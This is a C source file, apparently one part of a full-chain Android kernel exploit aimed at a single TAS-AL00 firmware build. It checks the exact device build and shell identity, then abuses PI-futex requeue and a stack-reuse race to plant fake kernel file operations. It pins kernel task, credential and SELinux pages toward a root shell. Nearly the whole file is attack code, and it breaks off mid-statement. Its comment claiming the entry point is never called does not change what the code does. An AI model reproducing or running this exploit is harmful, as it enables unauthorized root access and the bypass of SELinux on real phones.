/*
 * Exact TAS-AL00 103.0.0.305C00 full-chain integration.
 *
 * This translation unit is linked into the offline-review ELF, but the
 * offline entry point never calls tas305_final_chain_entry().  It exists so
 * every stage is type checked and linked without authorizing device use.
 */
#define _GNU_SOURCE
#include "final_chain.h"

#include "ashmem_seed.h"
#include "capture.h"
#include "kbase_mmap_bridge.h"
#include "kbase_page_access.h"
#include "krw_broker.h"
#include "oq_staging.h"
#include "perf_leak.h"
#include "root_tail.h"
#include "sid_leak.h"
#include "target.h"
#include "tasksec_capture.h"
#include "w_reuse.h"

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SYS_sched_setattr
#define SYS_sched_setattr 274
#endif

#define FUTEX_WAKE_PRIVATE_LOCAL (1 | 128)
#define FUTEX_CMP_REQUEUE_PI_PRIVATE_LOCAL (12 | 128)
#define FUTEX_WAITERS_BIT_LOCAL 0x80000000U
#define FUTEX_TID_MASK_LOCAL 0x3fffffffU
#define TASK_PI_BLOCKED_ON_OFF_LOCAL TASK_PI_BLOCKED_ON_OFF
#define KBASE_FAKE_FOPS_AREA_OFF_LOCAL 0x40ULL
#define SHELL_CONTEXT_LOCAL "u:r:shell:s0"
#define BIONIC_FDTRACK_SIGNAL_LOCAL 39

struct sched_attr_local {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
};

static _Atomic int final_chain_entered;
static _Atomic int readonly_preflight_entered;
static uint32_t source_word;
static _Atomic uint32_t target_word, chain_word;
static struct w_reuse_context wctx;
static struct oq_context oq;

static _Noreturn void park_forever(const char *reason) {
    printf("FINAL_CHAIN_PARK reason=%s\n", reason ? reason : "unknown");
    fflush(NULL);
    const struct timespec nap = {.tv_sec = 3600, .tv_nsec = 0};
    for (;;) (void)nanosleep(&nap, NULL);
}

/* Used from the first target-SID write attempt through the broker's shared
 * DONE_OK proof.  A zero run_root_refresh return ends the mandatory quiet
 * window; the following no-I/O acceptance and post-quiet verification still
 * use this silent fail-closed park until their proofs are complete. */
static _Noreturn void park_forever_quiet(void) {
    const struct timespec nap = {.tv_sec = 3600, .tv_nsec = 0};
    for (;;) (void)nanosleep(&nap, NULL);
}

static void nap_1ms(void) {
    const struct timespec nap = {.tv_sec = 0, .tv_nsec = 1000000};
    (void)nanosleep(&nap, NULL);
}

static int property(const char *key, char *out, size_t capacity) {
    if (!key || !out || capacity < 2) return -1;
    int pipes[2];
    if (pipe2(pipes, O_CLOEXEC)) return -1;
    pid_t child = fork();
    if (child < 0) {
        close(pipes[0]);
        close(pipes[1]);
        return -1;
    }
    if (child == 0) {
        if (dup2(pipes[1], STDOUT_FILENO) < 0) _exit(127);
        close(pipes[0]);
        close(pipes[1]);
        char *const args[] = {(char *)"/system/bin/getprop", (char *)key,
                              NULL};
        char *const env[] = {(char *)"PATH=/system/bin", NULL};
        execve(args[0], args, env);
        _exit(127);
    }
    close(pipes[1]);
    size_t used = 0;
    int complete = 0, bad = 0;
    for (;;) {
        char ch = 0;
        ssize_t got = read(pipes[0], &ch, 1);
        if (got == 0) break;
        if (got < 0) {
            if (errno == EINTR) continue;
            bad = 1;
            break;
        }
        if (ch == '\n') {
            complete = 1;
            break;
        }
        if (used + 1 >= capacity) {
            bad = 1;
            break;
        }
        out[used++] = ch;
    }
    out[used] = 0;
    close(pipes[0]);
    int status = 0;
    while (waitpid(child, &status, 0) < 0)
        if (errno != EINTR) return -1;
    return complete && !bad && WIFEXITED(status) &&
                   WEXITSTATUS(status) == 0
               ? 0 : -1;
}

static int read_domain(char *out, size_t capacity) {
    if (!out || capacity < 2) return -1;
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t got = read(fd, out, capacity - 1U);
    int saved = errno;
    int close_result = close(fd);
    errno = saved;
    if (got <= 0 || (size_t)got >= capacity || close_result != 0) return -1;
    out[got] = 0;
    out[strcspn(out, "\r\n")] = 0;
    return 0;
}

static int read_boot_id(char out[64]) {
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t got = read(fd, out, 63);
    int saved = errno;
    int close_result = close(fd);
    errno = saved;
    if (got <= 0 || got >= 64 || close_result != 0) return -1;
    out[got] = 0;
    out[strcspn(out, "\r\n")] = 0;
    return out[0] ? 0 : -1;
}

static int read_kernel_version(char out[512]) {
    int fd = open("/proc/version", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    size_t used = 0;
    int complete = 0;
    while (used + 1U < 512U) {
        char ch = 0;
        ssize_t got = read(fd, &ch, 1);
        if (got == 0) {
            complete = used != 0;
            break;
        }
        if (got < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (ch == '\n') {
            complete = 1;
            break;
        }
        if (ch == '\r') continue;
        out[used++] = ch;
    }
    int saved = errno;
    int close_result = close(fd);
    errno = saved;
    out[used] = 0;
    return complete && close_result == 0 ? 0 : -1;
}

static int one_thread_only(void) {
    DIR *dir = opendir("/proc/self/task");
    if (!dir) return 0;
    unsigned count = 0;
    struct dirent *entry;
    while ((entry = readdir(dir)) != NULL) {
        char *end = NULL;
        errno = 0;
        long tid = strtol(entry->d_name, &end, 10);
        if (!errno && end && !*end && tid > 0) count++;
    }
    int close_result = closedir(dir);
    return close_result == 0 && count == 1;
}

static int pending_signals_empty(void) {
    sigset_t pending;
    if (sigpending(&pending)) return 0;
    for (int signal_number = 1; signal_number < NSIG; signal_number++)
        if (sigismember(&pending, signal_number) == 1) return 0;
    return 1;
}

static int signal_dispositions_safe(void) {
    for (int signal_number = 1; signal_number < NSIG; signal_number++) {
        if (signal_number == SIGKILL || signal_number == SIGSTOP) continue;
        struct sigaction action;
        errno = 0;
        if (sigaction(signal_number, NULL, &action)) {
            if (errno == EINVAL &&
                (signal_number == SIGRTMIN ||
                 signal_number == SIGRTMIN + 1))
                continue;
            return 0;
        }
        if (signal_number == SIGCHLD) {
            if (action.sa_handler != SIG_DFL ||
                (action.sa_flags & SA_NOCLDWAIT)) {
                printf("FINAL_SIGNAL_GATE signal=%d handler=%d "
                       "flags=0x%x\n", signal_number,
                       action.sa_handler == SIG_DFL
                           ? 0 : action.sa_handler == SIG_IGN ? 1 : 2,
                       action.sa_flags);
                return 0;
            }
        } else if (action.sa_handler != SIG_DFL &&
                   action.sa_handler != SIG_IGN) {
            /* Static Bionic unconditionally installs a no-op fdtrack
             * handler with signal(39, ...).  The exact linked implementation
             * is __libc_init_fdtrack: mov w0,#39; b signal, and its handler
             * is BTI+RET.  Exec cannot inherit a caught handler, so accept
             * only this runtime-installed signal/flag combination. */
            if (signal_number == BIONIC_FDTRACK_SIGNAL_LOCAL &&
                action.sa_flags == SA_RESTART) {
                puts("FINAL_SIGNAL_GATE bionic_fdtrack=accepted");
                continue;
            }
            printf("FINAL_SIGNAL_GATE signal=%d handler=2 flags=0x%x\n",
                   signal_number, action.sa_flags);
            return 0;
        }
    }
    return 1;
}

static int signal_mask_safe(void) {
    sigset_t current;
    if (pthread_sigmask(SIG_SETMASK, NULL, &current)) return 0;
    return sigismember(&current, SIGCHLD) == 0;
}

static int root_shell_target_gate(void) {
    if (access("/system/bin/sh", X_OK)) return -1;
    int fd = open("/system/bin/sh", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    struct stat metadata;
    int result = fstat(fd, &metadata);
    int saved = errno;
    int close_result = close(fd);
    errno = saved;
    if (result || close_result || !S_ISREG(metadata.st_mode) ||
        metadata.st_size <= 0 ||
        !(metadata.st_mode & (S_IXUSR | S_IXGRP | S_IXOTH)))
        return -1;
    printf("FINAL_SHELL_GATE dev=%llu ino=%llu mode=%o size=%lld\n",
           (unsigned long long)metadata.st_dev,
           (unsigned long long)metadata.st_ino,
           (unsigned)(metadata.st_mode & 07777),
           (long long)metadata.st_size);
    return 0;
}

static int exact_target_preflight(char boot_id[64]) {
    char build[128] = {0}, fingerprint[256] = {0}, domain[96] = {0};
    char kernel_version[512] = {0};
    long page = sysconf(_SC_PAGESIZE);
    errno = 0;
    long no_new_privs = prctl(PR_GET_NO_NEW_PRIVS, 0, 0, 0, 0);
    long seccomp = prctl(PR_GET_SECCOMP, 0, 0, 0, 0);
    int build_match =
        property("ro.build.version.incremental", build, sizeof(build)) == 0 &&
        strcmp(build, TAS305_BUILD) == 0;
    int fingerprint_match =
        property("ro.build.fingerprint", fingerprint,
                 sizeof(fingerprint)) == 0 &&
        strcmp(fingerprint, TAS305_FINGERPRINT) == 0;
    int domain_match = read_domain(domain, sizeof(domain)) == 0 &&
                       strcmp(domain, SHELL_CONTEXT_LOCAL) == 0;
    int boot_ok = read_boot_id(boot_id) == 0;
    int kernel_match = read_kernel_version(kernel_version) == 0 &&
                       strcmp(kernel_version, TAS305_PROC_VERSION) == 0;
    int ids_ok = getuid() == 2000 && geteuid() == 2000 &&
                 getgid() == 2000 && getegid() == 2000;
    int one_thread = one_thread_only();
    int pending_empty = pending_signals_empty();
    int dispositions_safe = signal_dispositions_safe();
    int mask_safe = signal_mask_safe();
    int shell_gate = root_shell_target_gate() == 0;
    if (!build_match || !fingerprint_match || !domain_match || !boot_ok ||
        !kernel_match || !ids_ok || page != 4096 || no_new_privs != 0 ||
        seccomp != 0 || !one_thread || !pending_empty ||
        !dispositions_safe || !mask_safe || !shell_gate) {
        fprintf(stderr,
                "FINAL_TARGET_GATE refused build=%d fingerprint=%d "
                "kernel=%d domain=%d boot=%d ids=%d page=%d nnp=%d "
                "seccomp=%d one_thread=%d pending_empty=%d "
                "sigdisp=%d sigmask=%d shell=%d\n",
                build_match, fingerprint_match, kernel_match, domain_match,
                boot_ok, ids_ok, page == 4096, no_new_privs == 0,
                seccomp == 0, one_thread, pending_empty,
                dispositions_safe, mask_safe, shell_gate);
        return -1;
    }
    printf("FINAL_TARGET_GATE exact build=%s boot=%s domain=%s\n",
           build, boot_id, domain);
    return 0;
}

static int wait_state_exact(const _Atomic int *state, int wanted,
                            unsigned timeout_ms) {
    for (unsigned i = 0; i < timeout_ms; i++) {
        int value = atomic_load_explicit(state, memory_order_acquire);
        if (value == wanted) return 0;
        if (value < 0) return -1;
        nap_1ms();
    }
    return -1;
}

static int wait_word_owner_waiters(const _Atomic uint32_t *word,
                                   pid_t owner_tid, unsigned timeout_ms) {
    for (unsigned i = 0; i < timeout_ms; i++) {
        uint32_t value = atomic_load_explicit(word, memory_order_acquire);
        if ((value & (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
            (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)owner_tid))
            return 0;
        nap_1ms();
    }
    return -1;
}

static int wait_q_blocked(unsigned timeout_ms) {
    for (unsigned i = 0; i < timeout_ms; i++) {
        if (atomic_load_explicit(&oq.q_state, memory_order_acquire) !=
            OQ_QUEUE_ENTERED_L2)
            return -1;
        struct oq_observation observation;
        if (oq_observe(&oq, &observation) == 0 &&
            (observation.q.state == 'S' || observation.q.state == 'D') &&
            (observation.l2_word &
             (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
                (FUTEX_WAITERS_BIT_LOCAL |
                 (uint32_t)observation.o.tid))
            return 0;
        nap_1ms();
    }
    return -1;
}

static int wait_oq_chain_surface(unsigned timeout_ms) {
    for (unsigned i = 0; i < timeout_ms; i++) {
        struct oq_observation observation;
        if (oq_observe(&oq, &observation) == 0 &&
            observation.observable_preconditions &&
            atomic_load_explicit(&oq.o_state, memory_order_acquire) ==
                OQ_OWNER_ENTERED_L1 &&
            atomic_load_explicit(&oq.q_state, memory_order_acquire) ==
                OQ_QUEUE_ENTERED_L2)
            return 0;
        nap_1ms();
    }
    return -1;
}

static int wait_w_sleep(int expected_stage, unsigned timeout_ms,
                        struct oq_observation *out) {
    if (!out) return -1;
    for (unsigned i = 0; i < timeout_ms; i++) {
        if (atomic_load_explicit(&wctx.stage, memory_order_acquire) !=
            expected_stage)
            return -1;
        struct oq_observation observation;
        if (oq_observe(&oq, &observation) == 0 &&
            (observation.w.state == 'S' || observation.w.state == 'D') &&
            atomic_load_explicit(&wctx.stage, memory_order_acquire) ==
                expected_stage) {
            *out = observation;
            return 0;
        }
        nap_1ms();
    }
    return -1;
}

static int post_requeue_chain_ok(const struct oq_observation *observation) {
    pid_t o_tid = atomic_load_explicit(&oq.o_tid, memory_order_acquire);
    pid_t q_tid = atomic_load_explicit(&oq.q_tid, memory_order_acquire);
    return observation && observation->phase == OQ_PHASE_REQUEUE_STARTED &&
           observation->owner_state == OQ_OWNER_ENTERED_L1 &&
           observation->queue_state == OQ_QUEUE_ENTERED_L2 &&
           observation->o_l2_held == 1 && observation->o_l1_held == 0 &&
           observation->q_l2_held == 0 && !observation->owner_errno &&
           !observation->queue_errno && observation->w.tid == wctx.tid &&
           observation->o.tid == o_tid && observation->q.tid == q_tid &&
           (observation->o.state == 'S' || observation->o.state == 'D') &&
           (observation->q.state == 'S' || observation->q.state == 'D') &&
           (observation->l1_word &
            (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
               (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)wctx.tid) &&
           (observation->l2_word &
            (FUTEX_WAITERS_BIT_LOCAL | FUTEX_TID_MASK_LOCAL)) ==
               (FUTEX_WAITERS_BIT_LOCAL | (uint32_t)o_tid);
}

static int wait_w_pre_cleanup(unsigned timeout_ms) {
    for (unsigned i = 0; i < timeout_ms; i++) {
        int stage = atomic_load_explicit(&wctx.stage, memory_order_acquire);
        uint32_t l1 = atomic_load_explicit(&chain_word,
                                           memory_order_acquire);
        if ((stage == W_REUSE_CLEAN_EXIT || stage == W_REUSE_ERROR) && !l1)
            return 0;
        nap_1ms();
    }
    return -1;
}

static int abort_before_requeue(const char *reason, pthread_t wt, int have_w,
                                pthread_t ot, int have_o, pthread_t qt,
                                int have_q, int have_oq) {
    printf("FINAL_PRE_REQUEUE_ABORT reason=%s\n", reason);
    if (have_oq && oq_abort_pre_requeue(&oq) != 0) park_forever(reason);
    if (have_w) {
        atomic_store_explicit(&wctx.abort_pre_requeue, 1,
                              memory_order_release);
        (void)syscall(SYS_futex, &source_word, FUTEX_WAKE_PRIVATE_LOCAL,
                      INT_MAX, NULL, NULL, 0);
        if (wait_w_pre_cleanup(7000) || pthread_join(wt, NULL))
            park_forever(reason);
    }
    if (have_oq && oq_wait_cleanup(&oq, 7000)) park_forever(reason);
    if ((have_o && pthread_join(ot, NULL)) ||
        (have_q && pthread_join(qt, NULL)))
        park_forever(reason);
    return -1;
}

static uint64_t page_base(uint64_t address) {
    return address & ~(uint64_t)(KBASE_MMAP_PAGE_SIZE - 1U);
}

static int checked_range(uint64_t base, uint64_t offset, size_t length,
                         uint64_t *start) {
    if (!start || !length || base > UINT64_MAX - offset) return -1;
    uint64_t value = base + offset;
    if (value > UINT64_MAX - (length - 1U)) return -1;
    *start = value;
    return 0;
}

static int pin_layout_supported(const struct taskcred_snapshot *tc,
                                uint64_t tasksec, uint64_t w_task) {
    const size_t task_length =
        TASK_CRED_OFF + sizeof(uint64_t) - TASK_PID_OFF;
    const size_t cred_length =
        CRED_SECURITY_OFF + sizeof(uint64_t) - CRED_UID_OFF;
    uint64_t w_pi = 0, task_start = 0, cred_start = 0, tasksec_start = 0;
    if (!tc ||
        checked_range(w_task, TASK_PI_BLOCKED_ON_OFF_LOCAL,
                      sizeof(uint64_t), &w_pi) ||
        checked_range(tc->task, TASK_PID_OFF, task_length, &task_start) ||
        checked_range(tc->cred, CRED_UID_OFF, cred_length, &cred_start) ||
        checked_range(tasksec, 0, SELINUX_TASKSEC_SIZE, &tasksec_start))
        return 0;
    return page_base(w_pi) == page_base(w_pi + sizeof(uint64_t) - 1U) &&
           kbase_page_access_span_supported(task_start, task_length) &&
           kbase_page_access_span_supported(cred_start, cred_length) &&
           kbase_page_access_span_supported(tasksec_start,
                                            SELINUX_TASKSEC_SIZE);
}

static int pin_read_u64(const struct kbase_page_pin *pin, uint64_t address,
                        uint64_t *value) {
    return kbase_page_pin_read(pin, address, value, sizeof(*value)) ==
                   (ssize_t)sizeof(*value)
               ? 0 : -1;
}

static int sched_consume(pid_t tid, int nice_value) {
    struct sched_attr_local attr = {
        .size = sizeof(attr), .sched_policy = SCHED_BATCH,
        .sched_nice = nice_value
    };
    errno = 0;
    long result = syscall(SYS_sched_setattr, tid, &attr, 0);
    int saved_errno = errno;
    printf("FINAL_SCHED tid=%d nice=%d ret=%ld errno=%d\n", tid,
           nice_value, result, saved_errno);
    return result == 0 ? 0 : -1;
}

static int pin_required_pages(struct kbase_page_access *access,
                              const struct taskcred_snapshot *tc,
                              struct kbase_page_pin *w_pin,
                              struct kbase_pin_span *task_span,
                              struct kbase_pin_span *cred_span,
                              struct kbase_pin_span *tasksec_span,
                              uint64_t tasksec) {
    const size_t task_length =
        TASK_CRED_OFF + sizeof(uint64_t) - TASK_PID_OFF;
    const size_t cred_length =
        CRED_SECURITY_OFF + sizeof(uint64_t) - CRED_UID_OFF;
    uint64_t w_pi = 0, task_start = 0, cred_start = 0, tasksec_start = 0;
    if (checked_range(wctx.calibration.task, TASK_PI_BLOCKED_ON_OFF_LOCAL,
                      sizeof(uint64_t), &w_pi) ||
        checked_range(tc->task, TASK_PID_OFF, task_length, &task_start) ||
        checked_range(tc->cred, CRED_UID_OFF, cred_length, &cred_start) ||
        checked_range(tasksec, 0, SELINUX_TASKSEC_SIZE, &tasksec_start))
        return -1;
    if (kbase_page_access_pin(access, page_base(w_pi), w_pin) ||
        kbase_page_access_pin_span(access, task_start, task_length,
                                   task_span) ||
        kbase_page_access_pin_span(access, cred_start, cred_length,
                                   cred_span) ||
        kbase_page_access_pin_span(access, tasksec_start,
                                   SELINUX_TASKSEC_SIZE, tasksec_span))
        return -1;
    uint64_t blocked_on = 0;
    if (pin_read_u64(w_pin, w_pi, &blocked_on) ||
        blocked_on != wctx.calibration.waiter)
        return -1;
    printf("FINAL_PINS w_task=0x%016llx stale=0x%016llx "
           "main_task=0x%016llx cred=0x%016llx tasksec=0x%016llx\n",
           (unsigned long long)wctx.calibration.task,
           (unsigned long long)blocked_on,
           (unsigned long long)tc->task, (unsigned long long)tc->cred,
           (unsigned long long)tasksec);
    return 0;
}

static int unpin_if_live(struct kbase_page_access *access,
                         struct kbase_page_pin *pin) {
    return !pin->live || kbase_page_access_unpin(access, pin) == 0 ? 0 : -1;
}

static int unpin_span_if_live(struct kbase_page_access *access,
                              struct kbase_pin_span *span) {
    return !span->live ||
                   kbase_page_access_unpin_span(access, span) == 0
               ? 0 : -1;
}

static int run_two_write_chain(
    int fd, const struct ashmem_perf_leak *leak,
    const struct taskcred_snapshot *tc, uint64_t tasksec,
    uint32_t shell_sid, uint32_t installd_sid, uint64_t cap_mask,
    const struct kbase_mmap_plan *recovery_plan,
    const sigset_t *original_sigmask, struct tas305_krw_parent *broker) {
    pthread_t wt = 0, ot = 0, qt = 0;
    int have_w = 0, have_o = 0, have_q = 0, have_oq = 0;
    memset(&wctx, 0, sizeof(wctx));
    memset(&oq, 0, sizeof(oq));
    source_word = 0;
    atomic_store_explicit(&target_word, 0, memory_order_release);
    atomic_store_explicit(&chain_word, 0, memory_order_release);
    wctx.source_word = &source_word;
    wctx.target_pi_word = (uint32_t *)(void *)&target_word;
    wctx.chain_pi_word = (uint32_t *)(void *)&chain_word;
    wctx.planned_passes = 2;
    wctx.main_task = tc->task;
    wctx.parent_value = recovery_plan->fops_ptr;
    wctx.right_value = 0;
    wctx.left_value = leak->file + FILE_FOP_OFF;

    if (pthread_create(&wt, NULL, w_reuse_thread, &wctx)) return -1;
    have_w = 1;
    if (wait_state_exact(&wctx.stage, W_REUSE_CALIBRATED, 20000))
        return abort_before_requeue("W_calibration", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    if (wctx.calibration.task == tc->task ||
        !tas305_kernel_ptr(wctx.calibration.task) ||
        wctx.calibration.waiter - wctx.calibration.fdset != 0x30)
        return abort_before_requeue("W_identity", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    if (!pin_layout_supported(tc, tasksec, wctx.calibration.task))
        return abort_before_requeue("pin_layout_pre_W1", wt, have_w, ot,
                                   have_o, qt, have_q, have_oq);
    uint64_t zero_target = wctx.calibration.task +
                           TASK_PI_BLOCKED_ON_OFF_LOCAL;
    if (zero_target < wctx.calibration.task + 0x10U)
        return abort_before_requeue("W_zero_overflow", wt, have_w, ot,
                                   have_o, qt, have_q, have_oq);
    wctx.second_parent_value = zero_target - 0x10U;
    wctx.second_right_value = 0;
    wctx.second_left_value = 0;

    if (oq_init(&oq, &chain_word, &target_word, wctx.tid, 15000))
        return abort_before_requeue("oq_init", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    have_oq = 1;
    atomic_store_explicit(&wctx.go_chain_lock, 1, memory_order_release);
    if (wait_state_exact(&wctx.stage, W_REUSE_CHAIN_HELD, 2000))
        return abort_before_requeue("W_L1_lock", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    if (pthread_create(&ot, NULL, oq_owner_thread, &oq))
        return abort_before_requeue("O_create", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    have_o = 1;
    if (wait_state_exact(&oq.o_state, OQ_OWNER_READY, 2000))
        return abort_before_requeue("O_ready", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    atomic_store_explicit(&oq.go_o_lock, 1, memory_order_release);
    if (wait_state_exact(&oq.o_state, OQ_OWNER_HOLDS_L2, 2000) ||
        (atomic_load_explicit(&target_word, memory_order_acquire) &
         FUTEX_TID_MASK_LOCAL) !=
            (uint32_t)atomic_load_explicit(&oq.o_tid, memory_order_acquire))
        return abort_before_requeue("O_L2_lock", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    if (pthread_create(&qt, NULL, oq_queue_thread, &oq))
        return abort_before_requeue("Q_create", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    have_q = 1;
    if (wait_state_exact(&oq.q_state, OQ_QUEUE_READY, 2000))
        return abort_before_requeue("Q_ready", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    atomic_store_explicit(&oq.go_q_lock, 1, memory_order_release);
    if (wait_state_exact(&oq.q_state, OQ_QUEUE_ENTERED_L2, 2000) ||
        wait_word_owner_waiters(
            &target_word,
            atomic_load_explicit(&oq.o_tid, memory_order_acquire), 1000) ||
        wait_q_blocked(1000))
        return abort_before_requeue("Q_L2_queue", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    atomic_store_explicit(&oq.go_o_chain, 1, memory_order_release);
    if (wait_state_exact(&oq.o_state, OQ_OWNER_ENTERED_L1, 2000) ||
        wait_word_owner_waiters(&chain_word, wctx.tid, 1000) ||
        wait_oq_chain_surface(1000))
        return abort_before_requeue("O_L1_queue", wt, have_w, ot, have_o, qt,
                                   have_q, have_oq);
    atomic_store_explicit(&wctx.go_source_wait, 1, memory_order_release);
    if (wait_state_exact(&wctx.stage, W_REUSE_WAIT_ENTER, 1000))
        return abort_before_requeue("W_source_enter", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);
    struct oq_observation before_requeue;
    if (wait_w_sleep(W_REUSE_WAIT_ENTER, 500, &before_requeue) ||
        !before_requeue.observable_preconditions)
        return abort_before_requeue("W_source_sleep", wt, have_w, ot,
                                   have_o, qt, have_q, have_oq);
    if (oq_mark_requeue_started(&oq))
        return abort_before_requeue("requeue_phase", wt, have_w, ot, have_o,
                                   qt, have_q, have_oq);

    int edeaddlk = 0;
    for (unsigned attempt = 1; attempt <= 30; attempt++) {
        fprintf(stderr, "DBG_RQ attempt=%u src=0x%08x tgt=0x%08x\n", attempt, source_word, (unsigned)target_word);
        /* 104.2.0.120 experiment: the proxy trylock CAS requires *uaddr2 == 0.
         * If the waiter's atomic PI attempt already stamped the word, clear it
         * (kernel-side PI state is unaffected; the word is just the user value). */
        if (getenv("GL_FORCE_TGT0") && atomic_load_explicit(&target_word, memory_order_acquire) != 0) {
            fprintf(stderr, "DBG_RQ_CLEAR tgt=0x%08x\n", (unsigned)atomic_load_explicit(&target_word, memory_order_acquire));
            atomic_store_explicit(&target_word, 0, memory_order_release);
        }
        errno = 0;
        long result = syscall(SYS_futex, &source_word,
                              FUTEX_CMP_REQUEUE_PI_PRIVATE_LOCAL, 1, 1,
                              (uint32_t *)(void *)&target_word, 0);
        int saved_errno = errno;
        printf("FINAL_REQUEUE attempt=%u ret=%ld errno=%d\n", attempt,
               result, saved_errno);
        if (result == -1 && saved_errno == EDEADLK) {
            edeaddlk = 1;
            break;
        }
        if (saved_errno == EAGAIN || saved_errno == EBUSY) {
            /* race: the target PI futex is not yet owned/stable; retry */
            const struct timespec retry_pause = {.tv_sec = 0, .tv_nsec = 5000000};
            (void)nanosleep(&retry_pause, NULL);
            continue;
        }
        if (result != 0 || saved_errno != 0) break;
        const struct timespec pause = {.tv_sec = 0, .tv_nsec = 2000000};
        (void)nanosleep(&pause, NULL);
    }
    if (!edeaddlk) park_forever("requeue_no_edeadlk");
    if (wait_state_exact(&wctx.stage, W_REUSE_WAIT_RETURN, 3500) ||
        wctx.wait_return != -1 || wctx.wait_errno != ETIMEDOUT)
        park_forever("W_wait_return");
    struct oq_observation post_requeue;
    if (oq_observe(&oq, &post_requeue) ||
        !post_requeue_chain_ok(&post_requeue))
        park_forever("post_requeue_surface");

    atomic_store_explicit(&wctx.go_reuse_select, 1, memory_order_release);
    if (wait_state_exact(&wctx.stage, W_REUSE_SELECT_ENTER, 1000))
        park_forever("W1_select_enter");
    struct oq_observation before_w1;
    if (wait_w_sleep(W_REUSE_SELECT_ENTER, 500, &before_w1) ||
        before_w1.w.proc_priority != 20 || before_w1.w.proc_nice != 0 ||
        before_w1.w.policy != SCHED_OTHER)
        park_forever("W1_sched_gate");
    fprintf(stderr, "DBG_W1 stage=%d sel_ret=%ld sel_errno=%d words=%llx,%llx,%llx,%llx,%llx\n",
            (int)atomic_load_explicit(&wctx.stage, memory_order_acquire),
            wctx.select_return, wctx.select_errno,
            (unsigned long long)wctx.select_read_words[0],
            (unsigned long long)wctx.select_read_words[1],
            (unsigned long long)wctx.select_read_words[2],
            (unsigned long long)wctx.select_read_words[3],
            (unsigned long long)wctx.select_read_words[4]); fflush(NULL);
    if (sched_consume(wctx.tid, 10) ||
        wait_state_exact(&wctx.stage, W_REUSE_SELECT_RETURN, 2500) ||
        wctx.select_return != 0 || wctx.select_read_words[0] != 130 ||
        wctx.select_read_words[1] || wctx.select_read_words[2] ||
        wctx.select_read_words[3] || wctx.select_read_words[4])
        park_forever("W1_write_gate");

    /* The broker was forked before any PFNMAP VMA.  Its recovery mmap is the
     * first operation through the newly installed fake fops. */
    if (!broker || tas305_krw_parent_open_after_w1(broker))
        park_forever("broker_recovery_open");
    /* Broker alias discovery retargets the shared area overlay.  It already
     * owns a verified recovery VMA, so the parent may now safely use the fake
     * ioctl to reinstall the recovery plan before its own first mmap. */
    if (kbase_mmap_bridge_apply_name(fd, recovery_plan))
        park_forever("parent_recovery_reseed");

    struct kbase_page_access access;
    struct kbase_page_pin w_pin = {0};
    struct kbase_pin_span task_span = {0}, cred_span = {0},
                          tasksec_span = {0};
    memset(&access, 0, sizeof(access));
    access.fd = -1;
    if (kbase_page_access_open(&access, fd, leak->area, leak->file,
                               leak->text_base, recovery_plan))
        park_forever("recovery_map_open");
    if (pin_required_pages(&access, tc, &w_pin, &task_span, &cred_span,
                           &tasksec_span, tasksec))
        park_forever("required_pin_gate");

    atomic_store_explicit(&wctx.go_second_calibration, 1,
                          memory_order_release);
    if (wait_state_exact(&wctx.stage, W_REUSE_SECOND_CALIBRATED, 15000) ||
        wctx.second_fdset != wctx.calibration.fdset)
        park_forever("W2_stack_calibration");
    atomic_store_explicit(&wctx.go_second_select, 1, memory_order_release);
    if (wait_state_exact(&wctx.stage, W_REUSE_SECOND_SELECT_ENTER, 1000))
        park_forever("W2_select_enter");
    struct oq_observation before_w2;
    if (wait_w_sleep(W_REUSE_SECOND_SELECT_ENTER, 500, &before_w2) ||
        before_w2.w.proc_priority != 30 || before_w2.w.proc_nice != 10 ||
        before_w2.w.policy != SCHED_BATCH)
        park_forever("W2_sched_gate");
    uint64_t blocked_on = 0;
    uint64_t blocked_address = wctx.calibration.task +
                               TASK_PI_BLOCKED_ON_OFF_LOCAL;
    if (pin_read_u64(&w_pin, blocked_address, &blocked_on) ||
        blocked_on != wctx.calibration.waiter)
        park_forever("W2_stale_pointer_gate");
    if (sched_consume(wctx.tid, 19) ||
        wait_state_exact(&wctx.stage, W_REUSE_SECOND_SELECT_RETURN, 4500))
        park_forever("W2_consumer_return");
    blocked_on = UINT64_MAX;
    int blocked_read_result =
        pin_read_u64(&w_pin, blocked_address, &blocked_on);
    int w2_return_ok = wctx.second_select_return == 0 &&
                       wctx.second_select_errno == 0;
    int w2_fdset_ok = wctx.second_select_read_words[0] == 139ULL &&
                      !wctx.second_select_read_words[1] &&
                      !wctx.second_select_read_words[2] &&
                      !wctx.second_select_read_words[3] &&
                      !wctx.second_select_read_words[4];
    int w2_zero_ok = !blocked_read_result && blocked_on == 0;
    printf("FINAL_W2_GATE ret=%ld errno=%d read0=0x%016llx "
           "read1=0x%016llx read2=0x%016llx read3=0x%016llx "
           "read4=0x%016llx pin_ret=%d blocked_on=0x%016llx "
